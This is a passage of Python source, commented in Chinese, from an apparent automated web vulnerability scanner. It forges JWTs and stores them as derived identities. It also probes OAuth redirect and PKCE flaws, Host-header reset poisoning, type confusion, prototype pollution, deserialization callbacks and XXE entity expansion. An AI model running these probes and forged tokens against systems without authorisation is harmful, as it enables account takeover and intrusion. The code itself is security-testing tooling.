                pr = oob.poll_token(oob_tok, task_id=str(task.get("task_id") or "jwt_jku"), wait_sec=0.3)
                if isinstance(pr, dict):
                    oob_hit = bool(pr.get("hit"))
                    oob_refs = [str(x) for x in (pr.get("evidence_refs") or ()) if isinstance(x, str) and x]
            except Exception:                                     # noqa: BLE001
                oob_hit = False
        kc_ref, kln, klp = audit_fn(
            rundir, method=method, url=endpoint, status=r_st,
            body=(getattr(r, "text", "") or "")[:400],
            identity=f"forged:{vec}", source="jwt_keychain", redact_body=True,
            extra={"vector": vec, "oob_hit": oob_hit},
        )
        ctx = _build_ctx(
            task, actor_id=f"forged:{vec}", req_method=method, req_url=endpoint,
            req_headers={"Authorization": "Bearer " + f_tok}, resp=r,
            baseline={"actor": "anonymous", "status": bare_st, "headers": _lower_headers(bare.headers), "body": bare.text or ""},
            contrast={"actor": f"forged:{vec}", "status": r_st, "headers": _lower_headers(r.headers), "body": r.text or ""},
            runtime=runtime,
            extra=extra_ctx_fn({"jwt_keychain": {"vector": vec, "forged": True, "bad_sig_status": bad_st, "oob_hit": oob_hit}}),
        )
        verdict = _pin_task_resource(
            evidence_assert.assess_evidence(
                "jwt_alg_none", r.text or "", json.dumps({"vector": vec, "forged": True}), r_st, "", context=ctx,
            ),
            endpoint,
        )
        if not (verdict.get("passed") and verdict.get("supported")):
            continue
        ev_refs = [x for x in (bare_ref, bad_ref, *oob_refs, kc_ref) if x]
        att = mk_att(task, method, endpoint, None, r_st, r.text or "", True, str(verdict.get("reason") or ""), source=f"jwt_keychain:{vec}")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=kc_ref or bare_ref, ev_refs=ev_refs, log_path=klp, audit_line=kln)
        if rundir and ep_origin:
            try:
                state.record_derived_artifact(
                    rundir,
                    {
                        "kind": "bearer_jwt", "name": f"jwt_{vec}.token", "value": f_tok,
                        "origin": endpoint, "source_task_id": str(task.get("task_id") or ""),
                        "source_ref": kc_ref or bare_ref,
                    },
                    target_origin=ep_origin,
                )
            except (ValueError, OSError):
                pass
            try:
                auth.register_derived_identity(
                    rundir,
                    {"identity_id": f"derived_jwt_{vec}", "origin": ep_origin, "bearer": f_tok, "claims": claims},
                    target_origin=ep_origin, reopen_blocked=True,
                )
            except Exception:                                     # noqa: BLE001
                pass
        return _commit_confirmed_finding(
            task, [att], attempts_out, attack="jwt_alg_none", endpoint=endpoint, method=method,
            title=f"JWT 密钥链伪造绕过（{vec}）：{endpoint}",
            model_evidence=r.text or "", request={"method": method, "url": endpoint, "body": None},
            response_short=r.text or "", evidence_ref=kc_ref or bare_ref, evidence_refs=ev_refs,
            source="harness:jwt_keychain", reason=str(verdict.get("reason") or ""), verdict=verdict,
        )
    return None


def _run_modern_web_diagnostic(
    task, attack, method, endpoint, parts, q_cands, b_cands, rc, runtime, attempts_out,
):
    """协议配置与输入校验诊断（GraphQL / OAuth / 重置域名 / 类型校验 / 对象合并 / 反序列化侧信道）。"""
    req_fn = runtime["request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    rundir = runtime.get("rundir")
    actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
    form_defs = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
    param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}

    def _emit_result(kind_name, req_m, req_u, req_body_str, resp_obj, extra_ctx, refs_list, title_prefix):
        r_st = getattr(resp_obj, "status_code", None)
        r_hdrs = _lower_headers(getattr(resp_obj, "headers", None))
        r_body = getattr(resp_obj, "text", None) or ""
        if not r_body and r_hdrs.get("location"):
            r_body = f"Location: {r_hdrs['location']}"
        r_ct = r_hdrs.get("content-type", "")
        ctx = _build_ctx(
            task, actor_id=actor_id, req_method=req_m, req_url=req_u,
            req_body=req_body_str, resp=resp_obj, runtime=runtime, extra=extra_ctx,
        )
        verdict = _pin_task_resource(
            evidence_assert.assess_evidence(
                kind_name, r_body,
                json.dumps({"method": req_m, "url": req_u, "data": req_body_str or ""}),
                r_st, json.dumps({"status": r_st, "content_type": r_ct}), context=ctx,
            ),
            endpoint,
        )
        passed = bool(verdict.get("passed"))
        supported = bool(verdict.get("supported"))
        why = str(verdict.get("reason") or "")
        clean_refs = [r for r in dict.fromkeys(refs_list) if r]
        lead_ref = clean_refs[-1] if clean_refs else None
        att = mk_att(task, req_m, req_u, req_body_str, r_st, r_body, bool(passed and supported), why, source=f"modern:{attack}")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=lead_ref, ev_refs=clean_refs or None)
        if passed and supported:
            return _commit_confirmed_finding(
                task, [att], attempts_out, attack=attack, endpoint=endpoint, method=req_m,
                title=f"{title_prefix}：{endpoint}",
                model_evidence=r_body, request={"method": req_m, "url": req_u, "body": req_body_str or ""},
                response_short=r_body, evidence_ref=lead_ref, evidence_refs=clean_refs,
                source=f"harness:modern:{attack}", reason=why, verdict=verdict,
            )
        if verdict.get("tier") == evidence_assert.TIER_T2:
            fnd_t2 = _t2_finding_for(
                task, verdict, attack=attack, endpoint=endpoint, method=req_m,
                reason=why, evidence_ref=lead_ref, evidence_refs=clean_refs,
                body=r_body, request_body=req_body_str or "",
                source=f"harness:modern:{attack}",
            )
            if fnd_t2 is not None:
                _project_assert_fields(att, fnd_t2)
            _append_attempt(att, attempts_out)
            return fnd_t2
        return None

    # 1. GraphQL Schema 内省与无害 __typename 批量查询 / <=3 Alias 批处理 / Did you mean 建议泄露检查
    if attack == "graphql":
        gql_q = '{"query":"{__schema{queryType{name}mutationType{name}types{name kind fields{name}}}}"}'
        try:
            gr = req_fn("POST", endpoint, headers={"Content-Type": "application/json"}, data=gql_q.encode("utf-8"), timeout=10, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            gr = None
        if gr is None or getattr(gr, "status_code", 0) in (404, 405):
            gu = endpoint.split("?", 1)[0] + "?" + urllib.parse.urlencode({"query": "{__schema{types{name kind fields{name}}}}"})
            try:
                gr = req_fn("GET", gu, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                gr = None
        if gr is None:
            return None
        g_ref, _, _ = audit_fn(rundir, method="POST", url=endpoint, request_body=gql_q, status=getattr(gr, "status_code", None), body=(getattr(gr, "text", "") or "")[:800], source="modern:graphql")
        batch_ok = False
        alias_ok = False
        try:
            batch_q = '[{"query":"{__typename}"},{"query":"{__typename}"}]'
            br = req_fn("POST", endpoint, headers={"Content-Type": "application/json"}, data=batch_q.encode("utf-8"), timeout=8, allow_redirects=False)
            if getattr(br, "status_code", 0) == 200:
                bj = json.loads(getattr(br, "text", "") or "")
                batch_ok = isinstance(bj, list) and len(bj) == 2
        except Exception:                                         # noqa: BLE001
            batch_ok = False
        try:
            # D09: 受控 <=3Alias 批处理探针
            alias_q = '{"query":"{a1:__typename a2:__typename a3:__typename}"}'
            ar = req_fn("POST", endpoint, headers={"Content-Type": "application/json"}, data=alias_q.encode("utf-8"), timeout=8, allow_redirects=False)
            if getattr(ar, "status_code", 0) == 200:
                aj = json.loads(getattr(ar, "text", "") or "")
                adata = aj.get("data") if isinstance(aj, dict) and isinstance(aj.get("data"), dict) else {}
                alias_ok = all(k in adata for k in ("a1", "a2", "a3"))
        except Exception:                                         # noqa: BLE001
            alias_ok = False
        if rundir and getattr(gr, "status_code", 0) == 200:
            try:
                import artifact_ingest as _aing
                _aing.ingest_leaked_artifact(getattr(gr, "text", "") or "", source_url=endpoint, target_origin=contracts.url_origin(endpoint) or "", rundir=rundir, source_ref=g_ref or "")
            except Exception:                                     # noqa: BLE001
                pass
        res_intro = _emit_result(
            "graphql", "POST", endpoint, gql_q, gr,
            {"graphql_probe": {"probe_kind": "introspection", "batch_supported": batch_ok, "alias_batch_supported": alias_ok}},
            [g_ref], "未授权 GraphQL 内省暴露",
        )
        if res_intro is not None:
            return res_intro
        # D09: 内省关闭时，探测 Did you mean 字段建议泄露（单次组合探测）
        try:
            import artifact_ingest as _aing
            if _aing.graphql_blind_schema_enabled():
                sug_q = '{"query":"{ userx usersx mex accountx orderx itemx searchx configx }"}'
                sr = req_fn("POST", endpoint, headers={"Content-Type": "application/json"}, data=sug_q.encode("utf-8"), timeout=8, allow_redirects=False)
                if sr is not None:
                    s_txt = getattr(sr, "text", "") or ""
                    s_fields = _aing.extract_graphql_field_suggestions(s_txt)
                    if len(s_fields) >= 2:
                        s_ref, _, _ = audit_fn(rundir, method="POST", url=endpoint, request_body=sug_q, status=getattr(sr, "status_code", None), body=s_txt[:800], source="modern:graphql_suggestions")
                        return _emit_result(
                            "graphql", "POST", endpoint, sug_q, sr,
                            {"graphql_probe": {"probe_kind": "field_suggestions", "suggested_fields": s_fields, "batch_supported": batch_ok, "alias_batch_supported": alias_ok}},
                            [g_ref, s_ref], "GraphQL 字段建议未关闭泄露业务 Schema",
                        )
        except Exception:                                         # noqa: BLE001
            pass
        return None

    # 2. OAuth2 / OIDC 状态机验证（redirect_uri 安全白名单 / missing_state / PKCE 降级）
    if attack == "oauth_redirect":
        r_param = next((k for k in q_cands if k.lower() in ("redirect_uri", "redirect_url", "return_to", "callback")), "redirect_uri")
        t_host = (parts.hostname or "example").strip().lower()
        iso_req = runtime.get("isolated_request_fn") or req_fn
        client_id = str(form_defs.get("client_id") or "web")
        cand_redirects = [
            "https://parallax-canary.invalid/cb",
            f"https://{t_host}.parallax-canary.invalid/cb",
        ]
        if os.environ.get("FX_OAUTH_STATE_MACHINE", "1").strip() != "0":
            cand_redirects.append(f"https://{t_host}@parallax-canary.invalid/cb")
        for cand_u in cand_redirects:
            qm = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
            qm.setdefault("response_type", "code")
            qm.setdefault("client_id", client_id)
            qm[r_param] = cand_u
            test_u = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(qm, doseq=True), ""))
            try:
                or_resp = iso_req("GET", test_u, timeout=8, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                continue
            if or_resp is None:
                continue
            loc = _lower_headers(getattr(or_resp, "headers", None)).get("location", "")
            o_ref, _, _ = audit_fn(rundir, method="GET", url=test_u, status=getattr(or_resp, "status_code", None), body=(getattr(or_resp, "text", "") or "")[:400], source="modern:oauth_redirect", extra={"location": loc})
            fnd = _emit_result(
                "oauth_redirect", "GET", test_u, "", or_resp,
                {"oauth_redirect_probe": {"probe_kind": "redirect_uri_bypass", "canary_host": "parallax-canary.invalid", "location": loc, "param": r_param}},
                [o_ref], "授权端点 redirect_uri 校验缺陷",
            )
            if fnd is not None:
                return fnd

        # D12: missing_state 与 PKCE 降级状态机检查（仅使用同源虚拟回调，零凭据外泄）
        if os.environ.get("FX_OAUTH_STATE_MACHINE", "1").strip() != "0":
            ep_orig = contracts.url_origin(endpoint) or ""
            same_cb = f"{ep_orig}/callback" if ep_orig else "http://127.0.0.1/callback"
            # 2a. missing_state_code_issued
            qm_ns = {"response_type": "code", "client_id": client_id, r_param: same_cb}
            u_ns = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(qm_ns), ""))
            try:
                r_ns = iso_req("GET", u_ns, timeout=8, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                r_ns = None
            if r_ns is not None:
                loc_ns = _lower_headers(getattr(r_ns, "headers", None)).get("location", "")
                ns_ref, _, _ = audit_fn(rundir, method="GET", url=u_ns, status=getattr(r_ns, "status_code", None), body="", source="modern:oauth_missing_state", extra={"location": loc_ns})
                fnd_ns = _emit_result(
                    "oauth_redirect", "GET", u_ns, "", r_ns,
                    {"oauth_redirect_probe": {"probe_kind": "missing_state_code_issued", "location": loc_ns, "param": "state"}},
                    [ns_ref], "OAuth2/OIDC 授权端点缺失 state 仍签发授权码",
                )
                if fnd_ns is not None:
                    return fnd_ns
            # 2b. pkce_downgrade (仅当元数据声明支持 S256 时探测)
            cc_methods = task.get("oidc_code_challenge_methods") or rc.get("oidc_code_challenge_methods") or []
            if any(str(m).upper() == "S256" for m in (cc_methods if isinstance(cc_methods, (list, tuple)) else ())):
                qm_pk = {"response_type": "code", "client_id": client_id, r_param: same_cb, "state": "parallax_state_ctrl"}
                u_pk = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(qm_pk), ""))
                try:
                    r_pk = iso_req("GET", u_pk, timeout=8, allow_redirects=False)
                except Exception:                                 # noqa: BLE001
                    r_pk = None
                if r_pk is not None:
                    loc_pk = _lower_headers(getattr(r_pk, "headers", None)).get("location", "")
                    pk_ref, _, _ = audit_fn(rundir, method="GET", url=u_pk, status=getattr(r_pk, "status_code", None), body="", source="modern:oauth_pkce_downgrade", extra={"location": loc_pk})
                    fnd_pk = _emit_result(
                        "oauth_redirect", "GET", u_pk, "", r_pk,
                        {"oauth_redirect_probe": {"probe_kind": "pkce_downgrade", "location": loc_pk, "param": "code_challenge"}},
                        [pk_ref], "OAuth2/OIDC 授权端点允许降级跳过 PKCE",
                    )
                    if fnd_pk is not None:
                        return fnd_pk
        return None

    # 3. 密码重置转发 Host 头链接域名校验（仅使用虚拟 RFC 2606 邮箱，零真实账户干扰）
    if attack == "weak_reset_token":
        acct_field = next((k for k in (b_cands if method in contracts.WRITE_METHODS else q_cands) if k.lower() in ("email", "user", "username", "account", "login")), "email")
        canary_acct = "noreply-diag@parallax-canary.invalid"
        payload_r = {acct_field: canary_acct}
        try:
            if method in contracts.WRITE_METHODS:
                b_resp, _, b_body_s = _send_write_with_contract(req_fn, task, method, endpoint, payload_r)
                p_resp, _, p_body_s = _send_write_with_contract(
                    req_fn, task, method, endpoint, payload_r,
                    headers={"X-Forwarded-Host": "parallax-canary.invalid"},
                )
            else:
                ru = endpoint.split("?", 1)[0] + "?" + urllib.parse.urlencode(payload_r)
                b_resp = req_fn("GET", ru, timeout=8, allow_redirects=False)
                p_resp = req_fn("GET", ru, headers={"X-Forwarded-Host": "parallax-canary.invalid"}, timeout=8, allow_redirects=False)
                b_body_s = p_body_s = ""
        except Exception:                                         # noqa: BLE001
            return None
        if p_resp is None:
            return None
        b_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=b_body_s, status=getattr(b_resp, "status_code", None) if b_resp else None, body=(getattr(b_resp, "text", "") or "")[:400] if b_resp else "", source="modern:reset_baseline")
        p_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=p_body_s, status=getattr(p_resp, "status_code", None), body=(getattr(p_resp, "text", "") or "")[:600], source="modern:reset_host_check")
        return _emit_result(
            "weak_reset_token", method, endpoint, p_body_s, p_resp,
            {"host_poison_probe": {"canary_host": "parallax-canary.invalid", "baseline_body": getattr(b_resp, "text", "") if b_resp else ""}},
            [b_ref, p_ref], "密码重置链接信任外部转发 Host 头",
        )

    # 4. JSON 非字符串类型校验检查（要求 4xx 字符串负向基线对照）
    if attack == "type_confusion" and method in contracts.WRITE_METHODS:
        fields = (b_cands or ["password", "token"])[:3]
        base_payload = {
            f: contracts.typed_default_value(f, param_types=param_types, form_defaults=form_defs, as_json=True, fallback="parallax_user")
            for f in fields
        }
        target_f = next((f for f in fields if f.lower() in ("password", "pass", "pwd", "token", "code", "otp", "secret")), fields[-1])

        def _tc_payload(v_kind_val):
            structured_tc, _ptr_tc = _structured_write_payload(rc, target_f, v_kind_val)
            if structured_tc is not None:
                return structured_tc
            return dict(base_payload, **{target_f: v_kind_val})

        neg_payload = _tc_payload("parallax_invalid_ctrl_991")
        try:
            neg_resp = req_fn(method, endpoint, json=neg_payload, timeout=8, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            return None
        neg_st = getattr(neg_resp, "status_code", None)
        if neg_st not in (400, 401, 403, 422):
            return None
        neg_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=json.dumps(neg_payload), status=neg_st, body=(getattr(neg_resp, "text", "") or "")[:400], source="modern:type_confusion_ctrl")
        for v_kind, v_val in (("boolean_true", True), ("empty_array", [])):
            cand_pl = _tc_payload(v_val)
            cand_s = json.dumps(cand_pl, ensure_ascii=False)
            try:
                tr = req_fn(method, endpoint, json=cand_pl, timeout=8, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                continue
            if tr is None:
                continue
            t_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=cand_s, status=getattr(tr, "status_code", None), body=(getattr(tr, "text", "") or "")[:600], source="modern:type_confusion")
            fnd = _emit_result(
                "type_confusion", method, endpoint, cand_s, tr,
                {"type_confusion_probe": {"negative_baseline_status": neg_st, "param": target_f, "variant_kind": v_kind}},
                [neg_ref, t_ref], f"JSON 字段 {target_f} 类型混淆校验绕过",
            )
            if fnd is not None:
                return fnd
        return None

    # 5. JSON 对象深度合并隔离检查（带普通未知键不回显负向对照 + 即时空对象复位）
    if attack == "proto_pollution" and method in contracts.WRITE_METHODS:
        nonce = uuid.uuid4().hex[:8]
        ctrl_key = f"parallax_ctrl_{nonce}"
        mark_key = f"parallax_diag_{nonce}"
        proto_field = "_" + "_proto_" + "_"
        ctrl_body = json.dumps({ctrl_key: "1"})
        diag_body = json.dumps({proto_field: {mark_key: "1"}})
        try:
            cr = req_fn(method, endpoint, headers={"Content-Type": "application/json"}, data=ctrl_body.encode("utf-8"), timeout=8, allow_redirects=False)
            if cr is None:
                return None
            ctrl_seen = ctrl_key in (getattr(cr, "text", "") or "")
            if ctrl_seen:
                return None
            c_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=ctrl_body, status=getattr(cr, "status_code", None), body=(getattr(cr, "text", "") or "")[:400], source="modern:proto_ctrl")
            pr = req_fn(method, endpoint, headers={"Content-Type": "application/json"}, data=diag_body.encode("utf-8"), timeout=8, allow_redirects=False)
            if pr is None:
                return None
            p_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=diag_body, status=getattr(pr, "status_code", None), body=(getattr(pr, "text", "") or "")[:600], source="modern:proto_check")
            # 无论是否回显，发送空对象复位清理
            try:
                req_fn(method, endpoint, headers={"Content-Type": "application/json"}, data=json.dumps({proto_field: {}}).encode("utf-8"), timeout=5, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                pass
            return _emit_result(
                "proto_pollution", method, endpoint, diag_body, pr,
                {"proto_pollution_probe": {"marker_key": mark_key, "control_reflected": ctrl_seen}},
                [c_ref, p_ref], "JSON 对象合并未隔离原型键",
            )
        except Exception:                                         # noqa: BLE001
            return None

    # 6. 反序列化入口无害侧信道检查（仅基线对照 + 本地 OOB / 解析器异常识别，零执行链）
    if attack == "deserialization":
        oob = runtime.get("oob_listener")
        oob_tok_info = None
        if oob is not None and hasattr(oob, "issue_token"):
            try:
                oob_tok_info = oob.issue_token(str(task.get("task_id") or "deser"), kind="deserialization")
            except Exception:                                     # noqa: BLE001
                oob_tok_info = None
        cb_url = (oob_tok_info or {}).get("callback_url") or "http://127.0.0.1:9/parallax-diag"
        tok_id = (oob_tok_info or {}).get("token") or ""
        try:
            base_r = req_fn(method, endpoint, timeout=8, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            base_r = None
        base_txt = getattr(base_r, "text", "") if base_r is not None else ""
        b_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, status=getattr(base_r, "status_code", None) if base_r else None, body=base_txt[:400], source="modern:deser_baseline")
        diag_json = json.dumps({"$type": "Parallax.DiagnosticCheck", "callback": cb_url})
        try:
            if method in contracts.WRITE_METHODS:
                dr = req_fn(method, endpoint, headers={"Content-Type": "application/json"}, data=diag_json.encode("utf-8"), timeout=8, allow_redirects=False)
                req_u = endpoint
            else:
                p_key = (q_cands or ["data"])[0]
                req_u = endpoint.split("?", 1)[0] + "?" + urllib.parse.urlencode({p_key: diag_json})
                dr = req_fn("GET", req_u, timeout=8, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            return None
        if dr is None:
            return None
        oob_hit = False
        oob_refs = []
        if tok_id and oob is not None and hasattr(oob, "poll_token"):
            try:
                hit_res = oob.poll_token(tok_id, task_id=str(task.get("task_id") or "deser"), wait_sec=0.3)
                if isinstance(hit_res, dict):
                    oob_hit = bool(hit_res.get("hit"))
                    raw_oob_refs = hit_res.get("evidence_refs")
                    if isinstance(raw_oob_refs, list):
                        oob_refs = [str(r) for r in raw_oob_refs if isinstance(r, str) and r.strip()]
            except Exception:                                     # noqa: BLE001
                oob_hit = False
        d_ref, _, _ = audit_fn(rundir, method=method, url=req_u, request_body=diag_json, status=getattr(dr, "status_code", None), body=(getattr(dr, "text", "") or "")[:600], source="modern:deser_check")
        ev_refs = [r for r in [b_ref, *oob_refs, d_ref] if r]
        return _emit_result(
            "deserialization", method, req_u, diag_json, dr,
            {"deserialization_probe": {"baseline_body": base_txt, "oob_hit": oob_hit, "oob_token": tok_id}},
            ev_refs, "反序列化输入解析暴露面",
        )
    return None


def xxe_entity_diff_enabled() -> bool:
    """回滚开关：FX_L2_XXE_ENTITY_DIFF=0 关闭 XXE 无害内部实体三步差分原语。"""
    return os.environ.get("FX_L2_XXE_ENTITY_DIFF", "1").strip() != "0"


def _xxe_entity_carriers(task: dict, b_cands=None) -> list[tuple[str, str | None]]:
    """根据端点 request_contract 推导有界 XML 载荷载体（raw XML / multipart / JSON / form）。"""
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").lower()
    file_fields = contracts.sanitize_param_names(rc.get("file_fields") or ())
    param_cands = list(dict.fromkeys([
        *contracts.sanitize_param_names(b_cands or ()),
        *contracts.sanitize_param_names(rc.get("body_params") or ()),
        "xml",
    ]))[:2]
    carriers: list[tuple[str, str | None]] = []
    if "multipart" in ct or rc.get("has_file_input") is True or file_fields:
        for ff in (file_fields or ["file"])[:2]:
            carriers.append(("multipart", ff))
    if rc.get("json_like") is True or "json" in ct:
        for p in param_cands:
            carriers.append(("json", p))
        carriers.append(("xml", None))
    elif "form" in ct or "urlencoded" in ct:
        for p in param_cands:
            carriers.append(("form", p))
        carriers.append(("xml", None))
    else:
        carriers.append(("xml", None))
        for p in param_cands[:1]:
            carriers.append(("json", p))
    return list(dict.fromkeys(carriers))[:4]


def _run_xxe_entity_diff(task, runtime, *, attempts_out=None, auth_denied_out=None, b_cands=None):
    """三步无害内部实体差分检测 XML DTD/实体解析（零本地文件读、100% 跨平台、契约感知载体）。

    1) 普通 XML 基线；
    2) 内部实体定义拼接展开为随机 marker（且不含 <!ENTITY / <!DOCTYPE 原始回显）；
    3) 未定义实体负对照（确认不产出 marker）。
    """
    if not xxe_entity_diff_enabled():
        return None
    endpoint = str(task.get("endpoint") or "").strip()
    method = str(task.get("method") or "POST").strip().upper()
    if not endpoint or method not in contracts.WRITE_METHODS:
        return None
    if _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(urllib.parse.urlsplit(endpoint).path)):
        return None
    rundir = runtime.get("rundir")
    req_fn = runtime["request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]
    xml_hdrs = {"Content-Type": "application/xml", "Accept": "application/xml, text/xml, */*"}
    accept_hdrs = {"Accept": "application/json, application/xml, text/xml, */*"}

    tok = uuid.uuid4().hex[:8].upper()
    part_a = f"WSP{tok[:4]}"
    part_b = f"ENT{tok[4:]}"
    marker = part_a + part_b
    plain_tok = f"WSPPLAIN{tok}"
    undef_ent = f"wspundef{tok.lower()}"

    xml_plain = f'<?xml version="1.0" encoding="UTF-8"?><r>{plain_tok}</r>'
    xml_ent = (
        f'<?xml version="1.0" encoding="UTF-8"?>'
        f'<!DOCTYPE r [<!ENTITY wspa "{part_a}"><!ENTITY wspb "{part_b}">]>'
        f'<r>&wspa;&wspb;</r>'
    )
    xml_neg = (
        f'<?xml version="1.0" encoding="UTF-8"?>'
        f'<!DOCTYPE r [<!ENTITY wspok "{part_a}">]>'
        f'<r>&{undef_ent};</r>'
    )

    def _send_xml_carrier(kind_c: str, field_c: str | None, xml_payload: str):
        if kind_c == "json" and field_c:
            hdrs_c = {"Content-Type": "application/json", **accept_hdrs}
            body_obj = {field_c: xml_payload}
            resp_c = req_fn(method, endpoint, json=body_obj, headers=accept_hdrs, timeout=10, allow_redirects=False)
            return resp_c, hdrs_c, json.dumps(body_obj, ensure_ascii=False)
        if kind_c == "form" and field_c:
            hdrs_c = {"Content-Type": "application/x-www-form-urlencoded", **accept_hdrs}
            body_obj = {field_c: xml_payload}
            resp_c = req_fn(method, endpoint, data=body_obj, headers=accept_hdrs, timeout=10, allow_redirects=False)
            return resp_c, hdrs_c, urllib.parse.urlencode(body_obj)
        if kind_c == "multipart" and field_c:
            files_c = {field_c: ("payload.xml", xml_payload.encode("utf-8"), "application/xml")}
            resp_c = req_fn(method, endpoint, files=files_c, headers=accept_hdrs, timeout=10, allow_redirects=False)
            return resp_c, dict(accept_hdrs), f"multipart:{field_c}={xml_payload}"
        resp_c = req_fn(method, endpoint, data=xml_payload.encode("utf-8"), headers=xml_hdrs, timeout=10, allow_redirects=False)
        return resp_c, dict(xml_hdrs), xml_payload

    for kind_c, field_c in _xxe_entity_carriers(task, b_cands):
        try:
            base_resp, used_hdrs, _base_sent = _send_xml_carrier(kind_c, field_c, xml_plain)
        except Exception:                                         # noqa: BLE001
            continue
        if base_resp is None:
            continue
        base_st = getattr(base_resp, "status_code", None)
        base_body = getattr(base_resp, "text", None) or ""
        actor_id = (
            getattr(base_resp, "identity_used", None)
            or (runtime.get("task_auth") or {}).get("identity_id")
            or "anonymous"
        )
        if isinstance(base_st, int) and base_st in (401, 403):
            if isinstance(auth_denied_out, list):
                auth_denied_out.append(base_st)
            return None
        if isinstance(base_st, int) and base_st in (404, 405, 415):
            continue
        base_ref, _bln, _blp = audit_fn(
            rundir, method=method, url=endpoint, status=base_st, body=base_body[:600],
            identity=actor_id, source="xxe_entity_diff_baseline",
            extra={"carrier": kind_c, "field": field_c},
        )

        try:
            ent_resp, _eh, ent_sent = _send_xml_carrier(kind_c, field_c, xml_ent)
        except Exception:                                         # noqa: BLE001
            continue
        if ent_resp is None:
            continue
        ent_st = getattr(ent_resp, "status_code", None)
        ent_body = getattr(ent_resp, "text", None) or ""
        if not (isinstance(ent_st, int) and 200 <= ent_st < 300):
            continue
        if marker in base_body or marker not in ent_body:
            continue
        if "<!ENTITY" in ent_body or "<!DOCTYPE" in ent_body:
            continue

        # Step 3: 未定义实体负对照，防止模板原样/无条件输出误报
        try:
            neg_resp, _nh, _ns = _send_xml_carrier(kind_c, field_c, xml_neg)
        except Exception:                                         # noqa: BLE001
            neg_resp = None
        neg_body = getattr(neg_resp, "text", None) or "" if neg_resp is not None else ""
        neg_st = getattr(neg_resp, "status_code", None) if neg_resp is not None else None
        if neg_resp is not None and marker in neg_body:
            continue

        ent_ref, eln, elp = audit_fn(
            rundir, method=method, url=endpoint, status=ent_st, body=ent_body[:600],
            identity=actor_id, source="xxe_entity_diff",
            extra={"phase": "internal_entity_expanded", "negative_control_status": neg_st, "carrier": kind_c, "field": field_c},
        )
        neg_ref = None
        if neg_resp is not None:
            neg_ref, _nln, _nlp = audit_fn(
                rundir, method=method, url=endpoint, status=neg_st, body=neg_body[:300],
                identity=actor_id, source="xxe_entity_diff_negative",
            )
        ev_refs = [r for r in dict.fromkeys((base_ref, ent_ref, neg_ref)) if r]
        req_desc = json.dumps({"method": method, "url": endpoint, "headers": used_hdrs, "data": ent_sent}, ensure_ascii=False)
        ent_rh = json.dumps({"status": ent_st, "content_type": _lower_headers(getattr(ent_resp, "headers", None)).get("content-type", "")}, ensure_ascii=False)
        ctx = _build_ctx(
            task, actor_id=actor_id, req_method=method, req_url=endpoint,
            req_body=ent_sent, resp=ent_resp,
            baseline={"actor": actor_id, "url": endpoint, "method": method, "status": base_st, "body": base_body, "evidence_ref": base_ref},
            runtime=runtime,
            extra={"xxe_internal_entity": {"marker": marker, "negative_control_clean": True, "carrier": kind_c, "field": field_c}},
        )
        verdict = _pin_task_resource(
            evidence_assert.assess_evidence("xxe", ent_body, req_desc, ent_st, ent_rh, context=ctx),
            endpoint,
        )
        passed = bool(verdict.get("passed"))
        supported = bool(verdict.get("supported"))
        reason = str(verdict.get("reason") or "")
        att = mk_att(task, method, endpoint, req_desc, ent_st, ent_body, bool(passed and supported), reason, source="xxe_entity_diff")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=ent_ref or base_ref, ev_refs=ev_refs or None, log_path=elp, audit_line=eln)
        if not (passed and supported):
            _append_attempt(att, attempts_out)
            continue
        return _commit_confirmed_finding(
            task, [att], attempts_out, attack="xxe", endpoint=endpoint, method=method,
            title=f"XXE 实体解析：{endpoint} 展开自定义内部实体",
            model_evidence=ent_body,
            request={"method": method, "url": endpoint, "headers": used_hdrs, "data": ent_sent},
            response_short=ent_body,
            evidence_ref=ent_ref or base_ref,
            evidence_refs=ev_refs,
            source="harness:param_differential:xxe_entity_diff",
            reason=reason,
            verdict=verdict,
        )
    return None


def _run_param_differential_once(task, attempts, runtime, *, attempts_out=None, auth_denied_out=None):
    attack = str(task.get("attack") or "").strip().lower()
    endpoint = str(task.get("endpoint") or "")
    method = str(task.get("method") or "GET").upper()
    rundir = runtime.get("rundir")
    req_fn = runtime["request_fn"]
    audit_fn = runtime["audit_fn"]
    mk_att = runtime["harness_attempt_fn"]
    attach_att = runtime["attach_audit_fn"]

    if not endpoint:
        return None

    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    parts = urllib.parse.urlsplit(endpoint)
    q_names = [k for k, _ in urllib.parse.parse_qsl(parts.query, keep_blank_values=True)]
    focus = contracts.sanitize_param_names(task.get("focus_params") or ())
    need = contracts.sanitize_param_names(task.get("need_params") or ())
